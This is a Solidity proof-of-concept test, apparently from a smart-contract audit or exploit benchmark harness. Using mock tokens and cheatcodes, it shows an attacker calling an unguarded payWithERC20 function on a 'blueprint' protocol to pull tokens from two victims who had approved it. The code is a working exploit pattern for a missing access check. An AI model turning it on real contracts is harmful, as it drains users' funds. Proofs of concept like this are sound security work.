// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9113_L11b1_r2 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupVictim(address victim) private {
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_loss", 2e18);
        _impact("repeatable", 1);
        _impact("cond_admin_action", 1);

        address victim1 = address(0xBEEF);
        address victim2 = address(0xF00D);
        address attacker = address(0xCAFE);
        address thirdParty = address(0x1234);

        _victim(victim1);
        _victim(victim2);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Owner configures the payment token and a 1-token (18-decimal) create cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);

        // Two independent victims fund and approve the protocol (normal setup).
        _setupVictim(victim1);
        _setupVictim(victim2);

        uint256 before1 = mockToken.balanceOf(victim1);
        uint256 before2 = mockToken.balanceOf(victim2);

        // Attacker directly invokes the unrestricted payment helper to pull 1e18
        // from victim1, then repeats against victim2 to show repeatability.
        vm.startPrank(attacker);
        blueprint.payWithERC20(address(mockToken), 1e18, victim1, FEE_WALLET);
        blueprint.payWithERC20(address(mockToken), 1e18, victim2, FEE_WALLET);
        vm.stopPrank();

        // A third party is unaffected, confirming the drain is targeted.
        assertEq(mockToken.balanceOf(thirdParty), 0, "third party unexpectedly charged");

        assertEq(before1 - mockToken.balanceOf(victim1), 1e18, "victim1 not overcharged");
        assertEq(before2 - mockToken.balanceOf(victim2), 1e18, "victim2 not overcharged");
        assertEq(mockToken.balanceOf(FEE_WALLET), 2e18, "fee wallet not credited");
    }
}

